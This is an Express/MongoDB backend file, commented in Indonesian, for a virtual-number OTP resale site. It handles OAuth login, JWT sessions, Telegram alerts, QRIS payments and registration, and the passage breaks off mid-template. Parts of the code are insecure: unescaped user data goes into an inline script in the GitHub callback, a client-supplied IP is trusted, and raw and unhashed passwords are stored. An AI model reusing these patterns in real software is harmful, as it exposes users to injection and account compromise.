
const express = require('express');
const mongoose = require('mongoose');
const bcrypt = require('bcryptjs');
const jwt = require('jsonwebtoken');
const crypto = require('crypto');
const axios = require('axios');
const cors = require('cors');
const qrcode = require('qrcode');
const path = require('path');
const nodemailer = require('nodemailer');
require('dotenv').config();

const settings = require('./settings');

const app = express();
app.use(express.json());
app.use(cors());

app.use(express.static(path.join(__dirname, 'public'))); 


// MIDDLEWARE EFEK DDOS UNTUK IP TERBLOKIR
app.use(async (req, res, next) => {
    const userIp = getRealIp(req); // Gunakan fungsi getRealIp yang baru

    try {
        const blockedUser = await User.findOne({ ipAddress: userIp, isIpBlocked: true });

        if (blockedUser) {
            // Efek DDoS: Block koneksi
            return res.status(403).send(`
                <div style="background:#000; color:#0f0; height:100vh; padding:50px; font-family:monospace;">
                    <h1 style="color:red;">403 FORBIDDEN</h1>
                    <h2>Access Denied - Security Firewall Activated.</h2>
                    <p>Your IP Address (<b>${userIp}</b>) has been permanently blocked due to malicious activity.</p>
                </div>
            `);
        }
        next();
    } catch (err) {
        next();
    }
});

// Fungsi pembantu untuk mengambil IP asli (taruh di atas file jika belum ada)
const getRealIp = (req) => {
    const forwardedIps = req.headers['x-forwarded-for'];
    if (forwardedIps) {
        return forwardedIps.split(',')[0].trim();
    }
    return req.headers['x-real-ip'] || req.socket.remoteAddress || 'Unknown IP';
};


// ==========================================
// 1. MONGODB CONNECTION
// ==========================================
let isConnected = false;
const connectDB = async () => {
    if (isConnected) return;
    try {
        if (!process.env.MONGODB_URI) throw new Error("MONGODB_URI belum diatur!");
        const db = await mongoose.connect(process.env.MONGODB_URI, { 
            useNewUrlParser: true, useUnifiedTopology: true 
        });
        isConnected = db.connections[0].readyState;
        console.log("MongoDB Terhubung");
    } catch (error) {
        console.error("MongoDB Connection Error:", error);
        throw new Error("Gagal terhubung ke Database");
    }
};

// ==========================================
// 🚀 SYSTEM AUTO-SWEEP (MENCEGAH BUG SALDO NYANGKUT)
// ==========================================
async function autoSweepPending(userId) {
    try {
        const now = Date.now();
        // 1. Sapu OTP yang nyangkut lebih dari 16 Menit (Otomatis Refund)
        const stuckOtps = await Transaction.find({ userId, type: 'order_otp', status: 'waiting' });
        for (const trx of stuckOtps) {
            const ageMins = (now - new Date(trx.createdAt).getTime()) / 60000;
            if (ageMins >= 16) { 
                const updated = await Transaction.findOneAndUpdate(
                    { _id: trx._id, status: 'waiting' },
                    { $set: { status: 'canceled' } },
                    { new: true }
                );
                if (updated) {
                    await User.findByIdAndUpdate(userId, { $inc: { balance: trx.amount } }); // AUTO REFUND
                }
            }
        }

        // 2. Sapu Deposit yang nyangkut lebih dari 30 Menit (Otomatis Expired)
        const stuckDeposits = await Transaction.find({ userId, type: 'deposit', status: { $in: ['pending', 'waiting'] } });
        for (const trx of stuckDeposits) {
            const ageMins = (now - new Date(trx.createdAt).getTime()) / 60000;
            if (ageMins >= 30) { 
                await Transaction.findOneAndUpdate(
                    { _id: trx._id, status: { $in: ['pending', 'waiting'] } },
                    { $set: { status: 'cancel' } } // Deposit cancel tidak di-refund krn uang belum masuk
                );
            }
        }
    } catch (e) { console.error("Auto-Sweep Error:", e.message); }
}

// ==========================================
// 2. DATABASE SCHEMAS
// ==========================================
const userSchema = new mongoose.Schema({
    username: { type: String, required: true, unique: true },
    email: { type: String, required: true, unique: true },
    password: { type: String, required: true },
    balance: { type: Number, default: 0 },
    referralCode: { type: String, unique: true },
    referredBy: { type: String, default: null },
    isAdmin: { type: Boolean, default: false },
    apiKey: { type: String, unique: true, sparse: true },
    isApiActive: { type: Boolean, default: true },
    joinDate: { type: Date, default: Date.now }
});
const User = mongoose.models.User || mongoose.model('User', userSchema);

// ==========================================
// 2. DATABASE SCHEMAS
// ==========================================
const transactionSchema = new mongoose.Schema({
    userId: { type: mongoose.Schema.Types.ObjectId, ref: 'User' },
    trxId: { type: String, unique: true },
    rumahOtpId: { type: String },
    provider: { type: String, default: 'rumahotp' },
    type: { type: String, enum: ['deposit', 'order_otp', 'referral_bonus', 'transfer_out', 'transfer_in', 'order_otp_jasaotp'] },
    serviceName: String,
    phoneNumber: String,
    amount: Number,
    fee: Number,
    total: Number,
    status: { type: String, default: 'pending' },
    otp_code: { type: String, default: '-' },
    server: { type: String, default: '2' },
    appLogo: { type: String, default: '' },
    hideFromList: { type: Boolean, default: false },
    createdAt: { type: Date, default: Date.now }
});
const Transaction = mongoose.models.Transaction || mongoose.model('Transaction', transactionSchema);



// ==========================================
// SCHEMA: NOTIFICATION (INFORMASI & PENGUMUMAN)
// ==========================================
const notifSchema = new mongoose.Schema({
    title: { type: String, required: true },
    message: { type: String, required: true },
    icon: { type: String, default: '📢' },
    category: { type: String, enum: ['info', 'promo', 'urgent'], default: 'info' },
    views: { type: Number, default: 0 },
    likes: { type: Number, default: 0 },
    fire_count: { type: Number, default: 0 },
    createdAt: { type: Date, default: Date.now }
});
const Notification = mongoose.models.Notification || mongoose.model('Notification', notifSchema);


// ==========================================
// SCHEMA: ADMIN KEDUA (SUB-ADMIN)
// ==========================================
const subAdminSchema = new mongoose.Schema({
    username: { type: String, required: true, unique: true },
    email: { type: String, required: true, unique: true },
    password: { type: String, required: true },
    balance: { type: Number, default: 0 }, // Saldo Komisi
    totalWithdrawn: { type: Number, default: 0 },
    role: { type: String, default: 'adminkedua' },
    createdAt: { type: Date, default: Date.now }
});
const SubAdmin = mongoose.models.SubAdmin || mongoose.model('SubAdmin', subAdminSchema);

// FUNGSI PEMBAGIAN KOMISI 50:50 OTOMATIS
async function distributeFeeToSubAdmin(feeAmount) {
    try {
        const subAdmins = await SubAdmin.find({});
        if (subAdmins.length === 0) return; // Jika belum ada admin kedua, lewati

        // Fee dibagi 2 (50% SuperAdmin, 50% AdminKedua)
        // Jika Admin Kedua ada lebih dari 1 orang, 50% itu dibagi rata ke mereka
        const splitAmount = (feeAmount / 2) / subAdmins.length;

        for (const admin of subAdmins) {
            admin.balance += splitAmount;
            await admin.save();
        }
    } catch (err) { console.error("Gagal bagi komisi:", err); }
}

// ==========================================
// SCHEMA: COUNTER (UNTUK AUTO INCREMENT TANPA DELAY/TABRAKAN)
// ==========================================
const counterSchema = new mongoose.Schema({
    _id: { type: String, required: true }, // Nama counter (contoh: 'trxId')
    seq: { type: Number, default: 0 }
});
const Counter = mongoose.models.Counter || mongoose.model('Counter', counterSchema);

// ==========================================
// SCHEMA: SESSION TRACKING
// ==========================================
const sessionSchema = new mongoose.Schema({
    userId: { type: mongoose.Schema.Types.ObjectId, ref: 'User', required: true },
    sessionId: { type: String, required: true, unique: true },
    ipAddress: { type: String, default: 'Unknown IP' },
    userAgent: { type: String, default: 'Unknown Browser' },
    deviceName: { type: String, default: 'Unknown Device' },
    createdAt: { type: Date, default: Date.now },
    lastActive: { type: Date, default: Date.now }
});
const Session = mongoose.models.Session || mongoose.model('Session', sessionSchema);


// Fungsi Helper untuk Membuat Session & Token Baru
async function createSessionAndToken(userId, req) {
    const sessionId = crypto.randomBytes(16).toString('hex');
    const userAgent = req.headers['user-agent'] || '';
    const ipAddress = req.headers['x-forwarded-for']?.split(',')[0] || req.socket.remoteAddress || 'Unknown IP';

    // Deteksi Perangkat Sederhana
    let deviceName = 'Perangkat Tidak Dikenal';
    if (userAgent.includes('Android')) deviceName = 'Android Mobile';
    else if (userAgent.includes('iPhone')) deviceName = 'Apple iPhone';
    else if (userAgent.includes('iPad')) deviceName = 'Apple iPad';
    else if (userAgent.includes('Windows')) deviceName = 'Windows PC';
    else if (userAgent.includes('Macintosh')) deviceName = 'MacBook / Mac OS';
    else if (userAgent.includes('Linux')) deviceName = 'Linux Desktop';

    // Simpan ke Database
    await Session.create({
        userId,
        sessionId,
        ipAddress,
        userAgent,
        deviceName
    });

    // Sign JWT dengan menyematkan sessionId
    return jwt.sign({ id: userId, sessionId }, process.env.JWT_SECRET, { expiresIn: '7d' });
}


// Fungsi Pintar Pen-generate ID Anti-Tabrakan
async function getNextTrxId() {
    // 1. Inisialisasi awal (Hanya berjalan 1x seumur hidup jika counter belum dibuat)
    let counterCheck = await Counter.findById('trxId');
    if (!counterCheck) {
        // Cari ID terbesar dari transaksi lama agar tidak mengulang dari 1
        const lastTrx = await Transaction.findOne({ trxId: /^WN\d+$/ }).sort({ _id: -1 });
        let startingSeq = 0;
        if (lastTrx && lastTrx.trxId) {
            const lastNumInt = parseInt(lastTrx.trxId.replace('WN', ''), 10);
            if (!isNaN(lastNumInt)) startingSeq = lastNumInt;
        }
        await Counter.create({ _id: 'trxId', seq: startingSeq });
    }

    // 2. ATOMIC INCREMENT: Jantung utamanya! Otomatis antre & +1 di level Database tanpa delay
    const updatedCounter = await Counter.findByIdAndUpdate(
        'trxId',
        { $inc: { seq: 1 } },
        { new: true, upsert: true }
    );

    return `WN${String(updatedCounter.seq).padStart(10, '0')}`;
}


// 1. Buat Skema Database Khusus MT (Agar Vercel tidak pelupa)
const mtSchema = new mongoose.Schema({
    target: String, // 'otp' atau 'deposit'
    active: { type: Boolean, default: false },
    endTime: { type: Number, default: 0 },
    image: { type: String, default: 'https://upload-image-ten.vercel.app/1c0cce.jpg' }
});
const Maintenance = mongoose.models.Maintenance || mongoose.model('Maintenance', mtSchema);

// ==========================================
// SCHEMA: APP SETTINGS (UNTUK SETTING FEE & UI)
// ==========================================
const appSettingSchema = new mongoose.Schema({
    _id: { type: String, default: 'global_settings' },
    otp_markup_percent: { type: Number, default: 10 },
    deposit_admin_fee: { type: Number, default: 0 },
    // Tambahan untuk Settings Logo UI
    main_logo: { type: String, default: 'https://files.catbox.moe/281krs.jpg' },
    favicon: { type: String, default: 'https://files.catbox.moe/281krs.jpg' }
});
const AppSetting = mongoose.models.AppSetting || mongoose.model('AppSetting', appSettingSchema);



// ==========================================
// 3. MIDDLEWARE (PROTEKSI JWT & API KEY)
// ==========================================


const RUMAHOTP_KEY = process.env.RUMAHOTP_API_KEY;

const protect = async (req, res, next) => {
    let token;
    let isApiKey = false;

    // 1. Cek apakah menggunakan API Key di custom header (x-api-key)
    if (req.headers['x-api-key']) {
        token = req.headers['x-api-key'];
        isApiKey = true;
    } 
    // 2. Cek apakah menggunakan Bearer token (Bisa JWT atau API Key)
    else if (req.headers.authorization && req.headers.authorization.startsWith('Bearer')) {
        token = req.headers.authorization.split(' ')[1];
        // Kenali jika itu adalah API Key kita (dimulai dengan wn_live_)
        if (token.startsWith('wn_live_')) {
            isApiKey = true;
        }
    }

    if (!token) return res.status(401).json({ success: false, message: 'Akses ditolak. Tidak ada token atau API Key.' });

    try {
        await connectDB();

        if (isApiKey) {
            // 🔥 JALUR DEVELOPER (API KEY)
            const user = await User.findOne({ apiKey: token }).select('-password');
            if (!user) return res.status(401).json({ success: false, message: 'API Key tidak valid atau telah dicabut.' });

            if (!user.isApiActive) return res.status(403).json({ success: false, message: 'API Key sedang dinonaktifkan oleh pengguna.' });

            // Cek apakah IP developer terblokir
            if (user.isIpBlocked) return res.status(403).json({ success: false, message: 'IP Server Anda diblokir.' });

            req.user = user;
            next();
        } else {
            // 🔥 JALUR WEBSITE BROWSER (JWT)
            if (!process.env.JWT_SECRET) throw new Error("JWT_SECRET belum diatur!");
            const decoded = jwt.verify(token, process.env.JWT_SECRET);
            
            if (decoded.sessionId) {
    const activeSession = await Session.findOne({ sessionId: decoded.sessionId });
    
    // Jika sesi tidak ditemukan di database, berarti sudah dihapus (Revoked)
    if (!activeSession) {
        return res.status(401).json({ success: false, message: 'Sesi telah dihentikan dari perangkat lain. Silakan login ulang.' });
    }

    // Update waktu aktif terakhir (Opsional)
    activeSession.lastActive = Date.now();
    await activeSession.save();
}

            const user = await User.findById(decoded.id).select('-password');
            if (!user) return res.status(401).json({ success: false, message: 'Pengguna tidak ditemukan.' });

            req.user = user;
            next();
        }
    } catch (err) {
        res.status(401).json({ success: false, message: 'Otorisasi gagal: Token tidak valid/kedaluwarsa' });
    }
};

const otpStore = {};

const OTP_TTL_MS = 5 * 60 * 1000;       // 5 menit masa berlaku OTP
const OTP_RESEND_COOLDOWN_MS = 60 * 1000; // 60 detik jeda minimum antar kirim ulang
const OTP_MAX_ATTEMPTS = 5;              // maksimal percobaan verifikasi salah sebelum OTP dicabut

function hashOtp(otp, email) {
    // Disalt dengan email supaya hash antar-user tidak bisa disamakan/dicocokkan silang
    return crypto.createHash('sha256').update(`${email}:${otp}`).digest('hex');
}

function cleanupExpiredOtp() {
    const now = Date.now();
    for (const key of Object.keys(otpStore)) {
        if (otpStore[key].expiredAt <= now) delete otpStore[key];
    }
}

// Tambahkan import ini di baris paling atas index.js bersama import lainnya
const { OAuth2Client } = require('google-auth-library');

// Masukkan Client ID Google Anda (Buat di console.cloud.google.com)
// HARUS SAMA DENGAN YANG DIISI DI FILE HTML
const GOOGLE_CLIENT_ID = '742850828138-ovupism7po19aui3h1q55h0psv6ki4dq.apps.googleusercontent.com'; 
const client = new OAuth2Client(GOOGLE_CLIENT_ID);

// ==========================================
// ENDPOINT: GOOGLE OAUTH LOGIN/REGISTER
// ==========================================
app.post('/api/auth/google', async (req, res) => {
    try {
        await connectDB();
        const { token, referral_code } = req.body;

        if (!token) return res.status(400).json({ success: false, message: 'Google Token is required' });

        // 1. Verifikasi Token langsung ke Server Google
        const ticket = await client.verifyIdToken({
            idToken: token,
            audience: GOOGLE_CLIENT_ID,
        });

        const payload = ticket.getPayload();
        const email = payload.email;
        const name = payload.name;
        // payload.picture (jika ingin menyimpan foto profil Google)

        // 2. Cek apakah user dengan email ini sudah ada di Database
        let user = await User.findOne({ email });

        // 3. Jika belum terdaftar, BUATKAN AKUN OTOMATIS (Register)
        if (!user) {
            // Hilangkan spasi di nama, tambah angka acak agar unik
            const baseName = name.replace(/\s+/g, '').toLowerCase().substring(0, 8);
            const randomTag = Math.floor(1000 + Math.random() * 9000);
            const generatedUsername = `${baseName}_${randomTag}`;

            // Password acak aman karena user ini login pakai Google
            const randomPassword = require('crypto').randomBytes(12).toString('hex');

            user = await User.create({
                username: generatedUsername,
                email: email,
                password: randomPassword,
                referredBy: referral_code || null,
                balance: 0,
                // avatar: payload.picture // opsional jika schema Anda mendukung
            });
        }

        // 4. Generate JWT Token untuk Sesi Website WarungNokos
        const jwtToken = jwt.sign(
            { id: user._id, role: user.role },
            process.env.JWT_SECRET,
            { expiresIn: '30d' }
        );

        res.status(200).json({ 
            success: true, 
            message: 'Otentikasi Google berhasil',
            token: jwtToken, 
            user: { id: user._id, username: user.username, email: user.email }
        });

    } catch (error) {
        console.error("Google Auth Error:", error);
        res.status(500).json({ success: false, message: 'Gagal memverifikasi akun Google.' });
    }
});

// Fungsi untuk membuat Hash acak ala WhatsApp (panjang standar 11 karakter)
        function generateRandomHash(length = 6) {
    const characters = 'GxJq2RhK9LmNpQrStUvWXyZaBcDeFgHiJkLmNoPqRsTuVwXxYz0123456789+$&#@/bAdCfEhIjMlOnQ';
    let result = '';
    for (let i = 0; i < length; i++) {
        result += characters.charAt(Math.floor(Math.random() * characters.length));
    }
    return result;
}

        function generateRandomHash2(length = 8) {
    const characters = 'GxJq2RhK9LmNpQrStUvWXyZaBcDeFgHiJkLmNoPqRsTuVwXxYz0123456789+$&#@/bAdCfEhIjMlOnQ';
    let result = '';
    for (let i = 0; i < length; i++) {
        result += characters.charAt(Math.floor(Math.random() * characters.length));
    }
    return result;
}


// ==========================================
// ENDPOINT: GITHUB OAUTH LOGIN/REGISTER
// ==========================================
app.get('/api/auth/github/callback', async (req, res) => {
    const code = req.query.code;

    // Jika user membatalkan login di halaman Github
    if (!code) {
        return res.redirect('/login?error=github_auth_failed');
    }

    try {
        // 1. Tukar kode dengan Access Token dari GitHub
        const tokenResponse = await axios.post('https://github.com/login/oauth/access_token', {
            client_id: process.env.GITHUB_CLIENT_ID,
            client_secret: process.env.GITHUB_CLIENT_SECRET,
            code: code
        }, {
            headers: { accept: 'application/json' }
        });

        const accessToken = tokenResponse.data.access_token;
        if (!accessToken) throw new Error("Gagal mendapatkan Access Token dari GitHub");

        // 2. Gunakan token untuk mengambil profil user dari GitHub
        const userResponse = await axios.get('https://api.github.com/user', {
            headers: { Authorization: `token ${accessToken}` }
        });

        const githubUser = userResponse.data;

        // 3. Ambil Email user (GitHub memisahkan API email jika diatur private oleh user)
        let primaryEmail = githubUser.email;
        if (!primaryEmail) {
            const emailResponse = await axios.get('https://api.github.com/user/emails', {
                headers: { Authorization: `token ${accessToken}` }
            });
            // Cari email utama yang sudah diverifikasi
            const primaryEmailObj = emailResponse.data.find(e => e.primary && e.verified);
            primaryEmail = primaryEmailObj ? primaryEmailObj.email : emailResponse.data[0].email;
        }

        if (!primaryEmail) {
            return res.redirect('/login?error=github_no_email');
        }

        // 4. Proses Database (Sama seperti Google Login)
        await connectDB();
        let user = await User.findOne({ email: primaryEmail });
        const userIp = getRealIp(req);

        if (!user) {
            // User Baru = Buat Akun
            const baseName = (githubUser.login || 'github_user').substring(0, 8);
            const randomTag = Math.floor(1000 + Math.random() * 9000);
            const generatedUsername = `${baseName}_${randomTag}`;
            const randomPassword = require('crypto').randomBytes(12).toString('hex');
            const myReferralCode = Math.random().toString(36).substring(2, 8).toUpperCase();

            user = await User.create({
                username: generatedUsername,
                email: primaryEmail,
                password: await bcrypt.hash(randomPassword, 10),
                referralCode: myReferralCode,
                balance: 0,
                ipAddress: userIp,
                isIpBlocked: false
            });
        } else {
            // User Lama = Update IP
            user.ipAddress = userIp;
            await user.save();
        }

        // Cek Blokir
        if (user.isIpBlocked) {
            return res.status(403).send("<h2 style='text-align:center; color:red; margin-top:50px;'>Akses Ditolak. Akun/IP Anda diblokir.</h2>");
        }

        // 5. Generate JWT Token dan Lempar ke Halaman Dashboard via HTML LocalStorage trik
        const jwtToken = jwt.sign({ id: user._id, role: user.role }, process.env.JWT_SECRET, { expiresIn: '30d' });

        // Trik redirect: Lempar ke halaman kosong yang akan menyimpan token lalu redirect ke dashboard
        res.send(`
            <html>
                <body>
                    <script>
                        localStorage.setItem('wn_token', '${jwtToken}');
                        localStorage.setItem('wn_username', '${user.username}');
                        localStorage.setItem('wn_email', '${user.email}');
                        window.location.href = '/dashboard';
                    </script>
                </body>
            </html>
        `);

    } catch (err) {
        console.error("Github Auth Error:", err.message);
        res.redirect('/login?error=github_server_error');
    }
});

// ==========================================
// 8. MIDDLEWARE & ENDPOINTS: ADMIN PANEL
// ==========================================

// Middleware Khusus Admin (Bypass Database)
const protectAdmin = async (req, res, next) => {
    let token;
    if (req.headers.authorization && req.headers.authorization.startsWith('Bearer')) {
        token = req.headers.authorization.split(' ')[1];
    }
    if (!token) return res.status(401).json({ success: false, message: 'Akses ditolak. Tidak ada token.' });

    try {
        const decoded = jwt.verify(token, process.env.JWT_SECRET);
        // Pastikan token yang dipakai adalah token superadmin
        if (decoded.role === 'superadmin') {
            next();
        } else {
            res.status(403).json({ success: false, message: 'Akses Ditolak. Anda bukan Admin.' });
        }
    } catch (err) {
        res.status(401).json({ success: false, message: 'Sesi Admin kedaluwarsa. Silakan login ulang.' });
    }
};

// ==========================================
// FUNGSI PENGIRIM NOTIFIKASI KE TELEGRAM (V2 API READY & ANTI ERROR 400)
// ==========================================
async function sendTelegramNotif(type, data) {
    try {
        const botToken = settings.telegram.bot_token;
        const channelId = settings.telegram.channel_id;

        if (!botToken || !channelId) return;

        // 👉 PENGAMAN HTML: Mengubah karakter berbahaya (<, >) menjadi aman untuk Telegram
        const escapeHtml = (text) => {
            if (!text) return "";
            return String(text).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
        };

        // 👉 PENGATURAN WAKTU LOKAL (WIB / UTC+7) MUTLAK ANTI-ERROR
        const now = new Date();
        const utc = now.getTime() + (now.getTimezoneOffset() * 60000);
        const wibDate = new Date(utc + (3600000 * 7)); // Tambah 7 Jam

        const months = ['Jan', 'Feb', 'Mar', 'Apr', 'Mei', 'Jun', 'Jul', 'Agt', 'Sep', 'Okt', 'Nov', 'Des'];
        const dateStr = `${String(wibDate.getDate()).padStart(2, '0')} ${months[wibDate.getMonth()]} ${wibDate.getFullYear()} • ${String(wibDate.getHours()).padStart(2, '0')}:${String(wibDate.getMinutes()).padStart(2, '0')} WIB`;

        let textMessage = "";
        let replyMarkup = {};

        // === TEMPLATE OTP BERHASIL ===
        if (type === 'otp') {
            // SENSOR NOMOR HP (Contoh: +62************365)
            let maskedPhone = data.phoneNumber || "-";
            if (maskedPhone.length >= 10) {
                const firstPart = maskedPhone.slice(0, 3);
                const lastPart = maskedPhone.slice(-3);
                const maskedLength = maskedPhone.length - 6;
                maskedPhone = firstPart + "*".repeat(maskedLength > 0 ? maskedLength : 6) + lastPart;
            }
            
            // Format OTP agar ada garis tengah (jika 6 digit)
            let displayOtp = String(data.otpCode);
            if (displayOtp.length === 6) {
                displayOtp = displayOtp.slice(0, 3) + '-' + displayOtp.slice(3);
            }

            const randomHash = generateRandomHash();
            const randomHash2 = generateRandomHash2();
            
            // 👉 PERBAIKAN: Amankan konten SMS asli & ganti </> jadi &lt;/&gt;
            const safeServiceName = escapeHtml(data.serviceName || 'Any');
            const safeFullSms = escapeHtml(data.fullSms);
            
            const fullSmsText = safeFullSms || `[WarungNokos]\n&lt;/&gt; Kode ${safeServiceName}: ${displayOtp};${randomHash2},Jangan berikan kode ini kepada siapapun!!${randomHash}`;

                        textMessage = `<b>OTP ORDER RECEIVED V1!! 🔐</b>\n\n` +
                          `Users: <code>${escapeHtml(data.username)}</code>\n` +
                          `ID: <code>${data.trxId}</code>\n` +
                          `Layanan: <b>${safeServiceName}</b>\n` +
                          `Nomor: <code>${maskedPhone}</code>\n` +
                          `SMS code: <code>${escapeHtml(data.otpCode)}</code>\n` +
                          `Harga: Rp ${data.price.toLocaleString('id-ID')}\n` +
                          `Tanggal: ${dateStr}\n\n` +
                          // 👇 PERUBAHAN ADA DI BARIS INI 👇
                          `<pre><code class="language-full_message">${fullSmsText}</code></pre>`;


            // Tombol Interaktif
            replyMarkup = {
                inline_keyboard: [
                    [
                        { text: displayOtp, copy_text: { text: String(data.otpCode) } }
                    ],
                    [
                        { text: "🛒 ORDERS", url: settings.urls.website || "https://warungnokos.web.id/login" },
                        { text: "🔥 SUPPORT", url: "https://t.me/cswarungnokos" }
                    ]
                ]
            };
        } 
        // === TEMPLATE DEPOSIT SUCCESS ===
        else if (type === 'deposit') {
            // Ambil data dengan fallback 0 agar tidak error
            const amount = data.amount || 0;
            const fee = data.fee || 0;
            const total = data.total || (amount + fee);

            textMessage = `💰<b>DEPOSIT SUCCESS!!</b>\n\n` +
                          `ID: <code>${data.trxId}</code>\n` +
                          `Users: <code>${escapeHtml(data.username)}</code>\n` +
                          `Saldo Masuk: <b>Rp ${amount.toLocaleString('id-ID')}</b>\n` +
                          `Metode: <b>${escapeHtml(data.method || 'QRIS Auto')}</b>\n` + 
                          `Tanggal: ${dateStr}\n\n` +
                          `<code>Dana telah diterima. Saldo pengguna sudah ditambahkan.</code>`;

            // Tombol Interaktif
            replyMarkup = {
                inline_keyboard: [
                    [
                        { text: "🛒 ORDERS", url: settings.urls.website || "https://warungnokos.web.id/login" },
                        { text: "ID TRX", copy_text: { text: data.trxId } }
                    ]
                ]
            };
        } else {
            return;
        }

        // Eksekusi API Telegram
        await axios.post(`https://api.telegram.org/bot${botToken}/sendMessage`, {
            chat_id: channelId,
            text: textMessage,
            parse_mode: 'HTML',
            reply_markup: replyMarkup
        });

    } catch (err) {
        console.error("Gagal mengirim notif Telegram:", err.message);
        if (err.response && err.response.data) {
            console.error("Detail Error Telegram:", JSON.stringify(err.response.data));
        }
    }
}

// ==========================================
// FUNGSI NOTIFIKASI TELEGRAM KHUSUS SMSCODE (V2)
// ==========================================
async function sendTelegramNotifSmsCode(type, data) {
    try {
        const botToken = settings.telegram.bot_token;
        const channelId = settings.telegram.channel_id;
        
        if (!botToken || !channelId) return;

        const escapeHtml = (text) => {
            if (!text) return "";
            return String(text).replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
        };

        const now = new Date();
        const utc = now.getTime() + (now.getTimezoneOffset() * 60000);
        const wibDate = new Date(utc + (3600000 * 7)); // Tambah 7 Jam
        
        const months = ['Jan', 'Feb', 'Mar', 'Apr', 'Mei', 'Jun', 'Jul', 'Agt', 'Sep', 'Okt', 'Nov', 'Des'];
        const dateStr = `${String(wibDate.getDate()).padStart(2, '0')} ${months[wibDate.getMonth()]} ${wibDate.getFullYear()} • ${String(wibDate.getHours()).padStart(2, '0')}:${String(wibDate.getMinutes()).padStart(2, '0')} WIB`;

        let textMessage = "";
        let replyMarkup = {};

        if (type === 'otp') {
            // SENSOR NOMOR HP
            let maskedPhone = data.phoneNumber || "-";
            if (maskedPhone.length >= 10) {
                const firstPart = maskedPhone.slice(0, 3);
                const lastPart = maskedPhone.slice(-3);
                const maskedLength = maskedPhone.length - 6;
                maskedPhone = firstPart + "*".repeat(maskedLength > 0 ? maskedLength : 6) + lastPart;
            }
            
            // Format OTP
            let displayOtp = String(data.otpCode);
            if (displayOtp.length === 6) {
                displayOtp = displayOtp.slice(0, 3) + '-' + displayOtp.slice(3);
            }

            const randomHash = generateRandomHash();
            const randomHash2 = generateRandomHash2();
            
            const safeServiceName = escapeHtml(data.serviceName || 'Any');
            
            // 🔥 AMBIL FULL SMS DARI SMSCODE (Jika kosong, pakai template fallback)
            const safeFullSms = escapeHtml(data.fullSms);
            const fullSmsText = safeFullSms || `[WarungNokos]\n&lt;/&gt; Kode ${safeServiceName}: ${displayOtp};${randomHash2},Jangan berikan kode ini kepada siapapun!!${randomHash}`;

            textMessage = `<b>OTP ORDER RECEIVED V2!! 🔐</b>\n\n` +
                          `Users: <code>${escapeHtml(data.username)}</code>\n` +
                          `ID: <code>${data.trxId}</code>\n` +
                          `Layanan: <b>${safeServiceName}</b>\n` +
                          `Nomor: <code>${maskedPhone}</code>\n` +
                          `SMS code: <code>${escapeHtml(data.otpCode)}</code>\n` +
                          `Harga: Rp ${data.price.toLocaleString('id-ID')}\n` +
                          `Tanggal: ${dateStr}\n\n` +
                          `<pre><code class="language-full_message">${fullSmsText}</code></pre>`;

            replyMarkup = {
                inline_keyboard: [
                    [ { text: displayOtp, copy_text: { text: String(data.otpCode) } } ],
                    [ { text: "🛒 ORDERS", url: settings.urls.website || "https://warungnokos.web.id/login" }, { text: "🔥 SUPPORT", url: "https://t.me/cswarungnokos" } ]
                ]
            };
        }

        await axios.post(`https://api.telegram.org/bot${botToken}/sendMessage`, {
            chat_id: channelId,
            text: textMessage,
            parse_mode: 'HTML',
            reply_markup: replyMarkup
        });

    } catch (err) {
        console.error("Gagal mengirim notif Telegram:", err.message);
    }
}



// Fungsi pembantu untuk mengambil setting
async function getAppSettings() {
    let appSet = await AppSetting.findById('global_settings');
    if (!appSet) {
        appSet = await AppSetting.create({ _id: 'global_settings', otp_markup_percent: 10, deposit_admin_fee: 0 });
    }
    return appSet;
}

// ==========================================
// FUNGSI GENERATE QRIS DINAMIS (CRC16)
// ==========================================

function crc16(str) {
    let crc = 0xFFFF;
    for (let c = 0; c < str.length; c++) {
        crc ^= str.charCodeAt(c) << 8;
        for (let i = 0; i < 8; i++) {
            if (crc & 0x8000) crc = (crc << 1) ^ 0x1021;
            else crc = crc << 1;
        }
    }
    return (crc & 0xFFFF).toString(16).toUpperCase().padStart(4, '0');
}

function generateDynamicQRIS(staticQRIS, amount) {
    let baseQRIS = staticQRIS.slice(0, -8); // Potong 8 karakter terakhir
    let amountStr = amount.toString();
    let amountLen = amountStr.length.toString().padStart(2, '0');
    let amountTag = `54${amountLen}${amountStr}`; // Buat Tag 54
    let toCalculate = baseQRIS + amountTag + "6304"; // Sisipkan Tag 54
    let newCrc = crc16(toCalculate); // Hitung CRC baru
    return toCalculate + newCrc;
}

//==========
const pendingRegistrations = {}; 

// ========================================================
// 1. ROUTE REGISTER (MENYIMPAN KE MEMORI & KIRIM EMAIL)
// ========================================================
app.post('/api/auth/register', async (req, res) => {
    try {
        await connectDB();
        const { username, email, password, referral_code, clientIp } = req.body; 

        // 1. Cek apakah Email atau Username sudah dipakai di DB
        const existingUser = await User.findOne({ $or: [{ email }, { username }] });
        if (existingUser) {
            return res.status(400).json({ success: false, message: 'Username atau Email sudah terdaftar!' });
        }

        // 2. Generate Token 20 Karakter Acak
        const verifyToken = crypto.randomBytes(10).toString('hex'); // Menghasilkan 20 huruf & angka

        // 3. Gunakan IP dari frontend, jika gagal fallback ke header proxy
        const finalIp = clientIp || req.headers['x-forwarded-for']?.split(',')[0] || req.socket.remoteAddress || 'Unknown IP';

        // 4. Simpan Data ke Memori (EXPIRED TETAP 5 MENIT)
        pendingRegistrations[verifyToken] = {
            username, 
            email, 
            password, // Password mentah (Akan di-hash saat verifikasi sukses)
            referral_code,
            finalIp,
            expiresAt: Date.now() + 5 * 60 * 1000 // Expired dalam 5 menit (5 * 60 * 1000 ms)
        };

        // 5. Buat URL Dinamis (Mendeteksi domain saat ini seperti warungnokos.web.id / .id)
        const protocol = req.headers['x-forwarded-proto'] || req.protocol;
        const host = req.headers.host;
        const verifyLink = `${protocol}://${host}/register/verify-email?token=${verifyToken}`;

        // 6. Siapkan NodeMailer
        const transporter = nodemailer.createTransport({
            host: process.env.SMTP_HOST || 'smtp.gmail.com',
            port: process.env.SMTP_PORT || 465,
            secure: true,
            auth: {
                user: process.env.SMTP_USER,
                pass: process.env.SMTP_PASS
            }
        });

        // Tampilan Email Dinamis, Elegan, Bersih (Warna: Hitam, Biru, Merah)
        const htmlTemplate = `
            <div style="font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif; background-color: #f8fafc; padding: 40px 20px;">
